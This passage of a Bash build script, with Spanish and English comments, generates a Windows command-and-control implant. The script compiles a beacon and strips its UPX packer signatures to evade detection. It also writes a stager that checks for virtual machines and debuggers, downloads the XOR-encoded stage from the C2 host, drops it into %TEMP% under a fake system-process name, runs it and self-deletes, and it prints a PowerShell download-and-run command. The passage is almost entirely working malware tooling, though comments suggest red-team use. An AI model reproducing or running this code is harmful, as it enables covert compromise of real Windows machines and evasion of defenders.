    if (GetCurrentDirectoryA(MAX_PATH, pwd)) {
        result_pwd = _strdup(pwd);
    } else {
        result_pwd = _strdup("unknown");
    }

    // Bucle principal
    while (1) {
        char* command = GetC2Command(C2_HOST, g_c2_path);
        if (command && strlen(command) > 0) {
            handleAdversary(command);
            free(command);
        }
        Sleep(GetJitteredSleep(SLEEP_BASE));
    }

    return 0;
}
EOF

echo "[+] Generated beacon.c"
make windows
make clean
make upx
echo "[+] Compiled: $OUTPUT"

# Verificar que el archivo existe
if [[ ! -f "$OUTPUT" ]]; then
    echo "Error: $OUTPUT no encontrado" >&2
    exit 1
fi

perl -e '
    $key = 0x33;
    open my $fh, "<", $ARGV[0] or die $!;
    binmode $fh;
    while (read($fh, $byte, 1)) {
        print chr(ord($byte) ^ $key);
    }
' "$OUTPUT" | base64 > "$BEACON"

echo "[+] Backup: $OUTPUT -> $BACKUP"
cp "$OUTPUT" "$BACKUP"

crc32() {
    python3 -c "
import sys
import zlib
try:
    with open('$1', 'rb') as f:
        data = f.read()
        crc = zlib.crc32(data) & 0xFFFFFFFF
        print('%08X' % crc)
except Exception as e:
    print('ERROR: %s' % e, file=sys.stderr)
    sys.exit(1)
"
}

echo "[+] CRC32 inicial:"
crc32 "$OUTPUT" || { echo "[-] Error calculating CRC32. Does the file exist?"; exit 1; }

# 1. Parchear firma UPX! en el cuerpo
echo "[+] Parcheando 'UPX!'..."
perl -i -0777 -pe 's/UPX!.{4}/\0\0\0\0\0\0\0\0/gs' "$OUTPUT"

# 2. Parchear nombres de secciones UPX0, UPX1, UPX2 en cabecera PE (binario exacto)
echo "[+] Parcheando nombres de secciones en cabecera PE..."
perl -i -0777 -pe 's/\x2E\x55\x50\x58\x30\x00\x00\x00/\x2E\x74\x65\x78\x74\x00\x00\x00/gs' "$OUTPUT"  # .UPX0 → .text
perl -i -0777 -pe 's/\x2E\x55\x50\x58\x31\x00\x00\x00/\x2E\x64\x61\x74\x61\x00\x00\x00/gs' "$OUTPUT"  # .UPX1 → .data
perl -i -0777 -pe 's/\x2E\x55\x50\x58\x32\x00\x00\x00/\x2E\x62\x73\x73\x00\x00\x00\x00/gs' "$OUTPUT"  # .UPX2 → .bss

# 3. Parchear cualquier cadena "UPX0", "UPX1", "UPX2" en TODO el binario (no solo headers)
echo "[+] Eliminando cadenas residuales UPX0/UPX1/UPX2 en cuerpo del binario..."
perl -i -0777 -pe 's/UPX0/SEC0/gs; s/UPX1/SEC1/gs; s/UPX2/SEC2/gs' "$OUTPUT"

# 4. Opcional: Parchear cadena de info UPX
echo "[+] Parcheando cadena informativa de UPX (si existe)..."
perl -i -0777 -pe 's/\$Info: This file is packed with the UPX executable packer.*/\$Info: This file is totally legit, bro./gs' "$OUTPUT"

echo "[+] CRC32 tras parches:"
crc32 "$OUTPUT" || { echo "[-] Error calculating CRC32 after patching."; exit 1; }

echo "[+] Verificando cadenas UPX:"
if strings "$OUTPUT" | grep -i UPX; then
    echo "[-] Oops! Traces remain. Consider more obfuscation."
else
    echo "[+] Clean! No UPX strings found."
fi

echo "[+] Payload ready for delivery!"

STAGE_SHA_HEX="$(sha256sum "$OUTPUT" | cut -d' ' -f1)"
echo "[+] Stage integrity pinned: $STAGE_SHA_HEX"

cat > stub.c << EOF
#include <windows.h>
#include <winhttp.h>
#include <wincrypt.h>
#include <stdio.h>
#include <stdlib.h>
#include <process.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "crypt32.lib")

// === CONFIGURATION ===
#define C2_URL "http://$C2_HOST:${STAGE_PORT:-80}/s/beacon_windows.enc"
#define C2_HOST_A "$C2_HOST"
#define C2_PORT ${STAGE_PORT:-80}
#define C2_PATH L"/s/beacon_windows.enc"
#define XOR_KEY 0x33
#define MAX_PAYLOAD_SIZE (1024 * 1024 * 64)  // 64 MB
#define STAGE_SHA256 "$STAGE_SHA_HEX"

// === STRUCTURES AND HELLGATE (for analysis evasion only) ===
typedef struct _UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} UNICODE_STRING, *PUNICODE_STRING;

typedef struct _LDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} LDR_DATA_TABLE_ENTRY, *PLDR_DATA_TABLE_ENTRY;

typedef struct _PEB_LDR_DATA {
    DWORD Length;
    DWORD Initialized;
    PVOID SsHandle;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
    LIST_ENTRY InLoadOrderModuleList;
} PEB_LDR_DATA, *PPEB_LDR_DATA;

typedef struct _PEB {
    BYTE Reserved1[2];
    BYTE BeingDebugged;
    BYTE Reserved2[1];
    PVOID Reserved3[2];
    PPEB_LDR_DATA Ldr;
} PEB, *PPEB;

void selfDestruct();

void selfDestruct() {
    printf("[*] Initiating self-destruct...\\n");
    fflush(stdout);
    
    char exePath[MAX_PATH];
    if (!GetModuleFileNameA(NULL, exePath, MAX_PATH)) {
        printf("[-] Failed to get executable path\\n");
        return;
    }
    
    // Eliminar del registro
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, 
        "Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run", 
        0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueA(hKey, "SystemMaintenance");
        RegCloseKey(hKey);
    }
    
    // Eliminar tarea programada
    system("schtasks /delete /tn \\"SystemMaintenanceTask\\" /f > nul 2>&1");
    
    // Preparar comando PowerShell robusto, ESCAPADO PARA BASH
    char cmd[2048];
    snprintf(cmd, sizeof(cmd),
        "cmd.exe /c "
        "timeout /t 3 > nul & "
        "powershell -Command \""
            "\$ErrorActionPreference='SilentlyContinue'; "
            "for(\$i=0; \$i -lt 5; \$i++){ "
                "Start-Sleep -Seconds 2; "
                "try{ Remove-Item -Force -Path '%s' -ErrorAction Stop; exit } catch{} "
            "}; "
            "Remove-ItemProperty -Path 'HKCU:\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run' -Name 'SystemMaintenance' -ErrorAction SilentlyContinue"
        "\" > nul 2>&1",
        exePath);
    
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);
    
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, 
                      CREATE_NO_WINDOW | DETACHED_PROCESS,
                      NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    } else {
        printf("[-] Failed to spawn cleanup process\n");
    }
    
    printf("[+] Self-destruct sequence activated. Exiting now...\n");
    fflush(stdout);
    
    ExitProcess(0);
}

HMODULE GetNtdllBase() {
    PEB* peb;
#ifdef _WIN64
    __asm__ volatile ("movq %%gs:0x60, %0" : "=r" (peb));
#else
    __asm__ volatile ("movl %%fs:0x30, %0" : "=r" (peb));
#endif

    if (!peb || !peb->Ldr) return NULL;

    LIST_ENTRY* list = peb->Ldr->InMemoryOrderModuleList.Flink;
    LIST_ENTRY* head = list;

    do {
        LDR_DATA_TABLE_ENTRY* entry = (LDR_DATA_TABLE_ENTRY*)((BYTE*)list - 0x10);
        if (entry->BaseDllName.Length == 20 && entry->BaseDllName.Buffer) {
            if (entry->BaseDllName.Buffer[0] == L'n' &&
                entry->BaseDllName.Buffer[1] == L't' &&
                entry->BaseDllName.Buffer[2] == L'd' &&
                entry->BaseDllName.Buffer[3] == L'l' &&
                entry->BaseDllName.Buffer[4] == L'l' &&
                entry->BaseDllName.Buffer[5] == L'.' &&
                entry->BaseDllName.Buffer[6] == L'd' &&
                entry->BaseDllName.Buffer[7] == L'l' &&
                entry->BaseDllName.Buffer[8] == L'l') {
                return (HMODULE)entry->DllBase;
            }
        }
        list = list->Flink;
    } while (list != head);

    return GetModuleHandleA("ntdll.dll");
}

// === ANTI-ANALYSIS (runtime-configurable) ===
// Compile-time defaults come from the build (AA_* env at gen_beacon time,
// sourced from payload.json anti_analysis); each check can be toggled at
// runtime per-run with the same-named environment variable set to 1.
// Example: set AA_SKIP_BIOS=1&& stub.exe  (skips only the BIOS vendor check)
#define AA_SKIP_DEBUGGER ${AA_SKIP_DEBUGGER:-0}
#define AA_SKIP_BIOS ${AA_SKIP_BIOS:-0}
#define AA_SKIP_UPTIME ${AA_SKIP_UPTIME:-0}
#define AA_SKIP_RAM ${AA_SKIP_RAM:-0}
#define AA_JITTER_SLEEP ${AA_JITTER_SLEEP:-0}
static const char* AA_BIOS_TOKENS[] = { ${AA_BIOS_TOKENS_C:-"VMWARE", "VBOX", "XEN", "QEMU", "INNOTEK"}, NULL };

static int aa_flag(const char* name, int deflt) {
    char buf[8] = {0};
    DWORD n = sizeof(buf);
    if (RegGetValueA(HKEY_CURRENT_USER, "Environment", name, RRF_RT_REG_SZ, NULL, buf, &n) == ERROR_SUCCESS
        || GetEnvironmentVariableA(name, buf, sizeof(buf)) > 0) {
        return buf[0] == '1';
    }
    return deflt;
}

BOOL anti_analysis() {
    if (!aa_flag("AA_SKIP_DEBUGGER", AA_SKIP_DEBUGGER) && IsDebuggerPresent()) return TRUE;

#ifdef LZ_ALLOW_VM
    // Compile-time escape hatch for lab VM builds only: no env/registry
    // knob ships in engagement binaries.
    return FALSE;
#endif

    if (!aa_flag("AA_SKIP_BIOS", AA_SKIP_BIOS)) {
        HKEY hKey;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "HARDWARE\\\\DESCRIPTION\\\\System", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
            char buffer[256];
            DWORD size = sizeof(buffer);
            if (RegQueryValueExA(hKey, "SystemBiosVersion", NULL, NULL, (LPBYTE)buffer, &size) == ERROR_SUCCESS) {
                for (int i = 0; AA_BIOS_TOKENS[i]; i++) {
                    if (strstr(buffer, AA_BIOS_TOKENS[i])) {
                        RegCloseKey(hKey);
                        return TRUE;
                    }
                }
            }
            RegCloseKey(hKey);
        }
    }

    if (!aa_flag("AA_SKIP_UPTIME", AA_SKIP_UPTIME) && GetTickCount() < 60000) return TRUE;

    MEMORYSTATUSEX mem;
    mem.dwLength = sizeof(mem);
    if (!aa_flag("AA_SKIP_RAM", AA_SKIP_RAM) && GlobalMemoryStatusEx(&mem) && mem.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) return TRUE;

    return FALSE;
}

// === XOR + BASE64 ===
void xor_data(unsigned char* data, size_t len) {
    for (size_t i = 0; i < len; i++) {
        data[i] ^= XOR_KEY;
    }
}

static BOOL verify_stage_sha256(const unsigned char* data, size_t len) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_HASH_HANDLE hHash = NULL;
    unsigned char digest[32];
    BOOL ok = FALSE;
    if (BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, NULL, 0) == 0 &&
        BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0) == 0 &&
        BCryptHashData(hHash, (PUCHAR)data, (ULONG)len, 0) == 0 &&
        BCryptFinishHash(hHash, digest, (ULONG)sizeof(digest), 0) == 0) {
        ok = TRUE;
    }
    if (hHash) BCryptDestroyHash(hHash);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
    if (!ok) return FALSE;
    const char* expected = STAGE_SHA256;
    if (lstrlenA(expected) != 64) return FALSE;
    for (int i = 0; i < 32; i++) {
        char hi = expected[i * 2], lo = expected[i * 2 + 1];
        char hex_hi = (digest[i] >> 4) < 10 ? '0' + (digest[i] >> 4) : 'a' + (digest[i] >> 4) - 10;
        char hex_lo = (digest[i] & 0xF) < 10 ? '0' + (digest[i] & 0xF) : 'a' + (digest[i] & 0xF) - 10;
        if ((hi >= 'A' && hi <= 'F' ? hi - 'A' + 'a' : hi) != hex_hi) return FALSE;
        if ((lo >= 'A' && lo <= 'F' ? lo - 'A' + 'a' : lo) != hex_lo) return FALSE;
    }
    return TRUE;
}

BOOL base64_decode(LPCSTR input, DWORD input_len, BYTE** output, DWORD* output_len) {
    *output_len = 0;
    if (!CryptStringToBinaryA(input, input_len, CRYPT_STRING_BASE64, NULL, output_len, NULL, NULL)) return FALSE;
    *output = (BYTE*)HeapAlloc(GetProcessHeap(), 0, *output_len);
    return *output && CryptStringToBinaryA(input, input_len, CRYPT_STRING_BASE64, *output, output_len, NULL, NULL);
}

// === DESCARGA ===
// WinHttp (not WinInet): WinInet is unsupported in session 0 services
// (WinRM, scheduled tasks) and silently fails there. Session 0 safe.
HGLOBAL download_payload() {
#if AA_JITTER_SLEEP > 0
    // Pre-fetch jitter is off by default: a sleeping stub before the stage
    // fetch is a free kill window for endpoint engines. Set
    // anti_analysis.pre_stage_jitter_sec in payload.json to re-enable.
    Sleep(AA_JITTER_SLEEP * 1000);
#endif
    wchar_t whost[256];
    size_t hostLen = strlen(C2_HOST_A);
    if (hostLen >= sizeof(whost) / sizeof(wchar_t)) return NULL;
    mbstowcs(whost, C2_HOST_A, hostLen);
    whost[hostLen] = 0;

    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                                     WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return NULL;

    HINTERNET hConnect = WinHttpConnect(hSession, whost, (USHORT)C2_PORT, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return NULL; }

    DWORD flags = (C2_PORT == 443) ? WINHTTP_FLAG_SECURE : 0;
#ifdef LZ_LAB_INSECURE_TLS
    DWORD sec_protocols = WINHTTP_FLAG_SECURE_PROTOCOL_TLS1_2;
    WinHttpSetOption(hSession, WINHTTP_OPTION_SECURE_PROTOCOLS, &sec_protocols, sizeof(sec_protocols));
#endif
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", C2_PATH, NULL,
                                            WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return NULL; }
#ifdef LZ_LAB_INSECURE_TLS
    if (flags) {
        DWORD sec_flags = SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                          SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &sec_flags, sizeof(sec_flags));
    }
#endif
    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return NULL;
    }
    if (!WinHttpReceiveResponse(hRequest, NULL)) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return NULL;
    }

    char* buffer = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, MAX_PAYLOAD_SIZE);
    if (!buffer) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return NULL;
    }

    DWORD total = 0;
    DWORD dwSize = 0;
    while (WinHttpQueryDataAvailable(hRequest, &dwSize) && dwSize > 0) {
        if (total + dwSize >= MAX_PAYLOAD_SIZE) break;
        DWORD dwRead = 0;
        if (!WinHttpReadData(hRequest, buffer + total, dwSize, &dwRead) || dwRead == 0) break;
        total += dwRead;
        dwSize = 0;
    }
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);

    if (total == 0) {
        HeapFree(GetProcessHeap(), 0, buffer);
        return NULL;
    }

    HGLOBAL hMem = GlobalAlloc(GMEM_MOVEABLE, total);
    if (hMem) {
        void* pMem = GlobalLock(hMem);
        if (pMem) {
            memcpy(pMem, buffer, total);
            GlobalUnlock(hMem);
        }
    }
    HeapFree(GetProcessHeap(), 0, buffer);
    return hMem;
}


// === MAIN ===
int main() {
    srand(GetTickCount());

    // Anti-analysis
    if (anti_analysis()) return 1;

    // Descargar
    HGLOBAL hPayload = download_payload();
    if (!hPayload) return 1;

    DWORD raw_len;
    BYTE* raw_payload = NULL;
    char* base64_data = (char*)GlobalLock(hPayload);
    if (!base64_decode(base64_data, GlobalSize(hPayload), &raw_payload, &raw_len)) {
        GlobalUnlock(hPayload);
        GlobalFree(hPayload);
        return 1;
    }
    GlobalUnlock(hPayload);
    GlobalFree(hPayload);

    xor_data(raw_payload, raw_len);

    if (!verify_stage_sha256(raw_payload, raw_len)) {
        HeapFree(GetProcessHeap(), 0, raw_payload);
        return 1;
    }

    // Obtener %TEMP%
    char temp_path[MAX_PATH];
    if (!GetTempPathA(MAX_PATH, temp_path)) {
        HeapFree(GetProcessHeap(), 0, raw_payload);
        return 1;
    }

    // More realistic random name
    char target_path[MAX_PATH];
    const char* prefixes[] = { "svchost", "dllhost", "msiexec", "wmiprvse", "spoolsv" };
    sprintf(target_path, "%s%s.exe", temp_path, prefixes[rand() % 5]);

    // Escribir archivo - SIN DELETE_ON_CLOSE
    HANDLE hFile = CreateFileA(target_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_TEMPORARY, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        HeapFree(GetProcessHeap(), 0, raw_payload);
        return 1;
    }

    DWORD written;
    BOOL success = WriteFile(hFile, raw_payload, raw_len, &written, NULL);
    CloseHandle(hFile);

    // Free payload AFTER writing
    HeapFree(GetProcessHeap(), 0, raw_payload);


    // Ejecutar
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);

    BOOL exec_ok = FALSE;
    if (CreateProcessA(target_path, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        Sleep(2000);  // Esperar a que el beacon inicie
        exec_ok = TRUE;
    }
    Sleep(3000); 
    selfDestruct();
    return exec_ok ? 0 : 1;
}
EOF
x86_64-w64-mingw32-gcc -o stub.exe stub.c -lwinhttp -ladvapi32 -lbcrypt -s -Os -static -fno-stack-protector -lcrypt32 -lmsvcrt ${AA_LAB_CFLAGS:-} && upx --best --ultra-brute  stub.exe
echo "powershell -c \"Invoke-WebRequest 'http://$C2_HOST/stub.exe' -OutFile 'stub.exe'; Start-Process 'stub.exe'\""
# === GENERATE RANDOM ID (12 alphanumeric characters) ===
ID=$(head /dev/urandom | tr -dc 'a-zA-Z0-9' | fold -w 12 | head -n 1)

# === FECHA ACTUAL ===
CREATED=$(date '+%Y-%m-%d %H:%M:%S')

# === BINARY PATH (adjust to your structure) ===
BINARY_PATH="$(pwd)/${OUTPUT}"
WORKING_PATH="$(pwd)"

# === PAYLOAD (usando C2_HOST y OUTPUT) ===
PAYLOAD="powershell -c 'Invoke-WebRequest 'http://${C2_HOST}/${OUTPUT}' -OutFile '${OUTPUT}'; Start-Process '${OUTPUT}''"

# === GENERAR EL ARCHIVO JSON ===
cat > implant_config_$CLIENT_ID.json << EOF
{
    "id": "$ID",
    "name": "$CLIENT_ID",
    "runtime_client_id": true,
    "binary": "$BINARY_PATH",
    "url_binary": "http://${C2_HOST}/${OUTPUT}",
    "os_id": "1",
    "os": "windows",
    "rhost": "",
    "log": "${CLIENT_ID}.log",
    "user_agent": "$USER_AGENT",
    "maleable_route": "$MALEABLE",
    "url": "$URL",
    "sleep": "6",
    "username": "$C2_USER",
    "password": "$C2_PASS",
    "working_path": "$WORKING_PATH",
    "payload": "$PAYLOAD",
    "created": "$CREATED"
}
EOF

echo "File 'implant_config_windows.json' generated successfully."
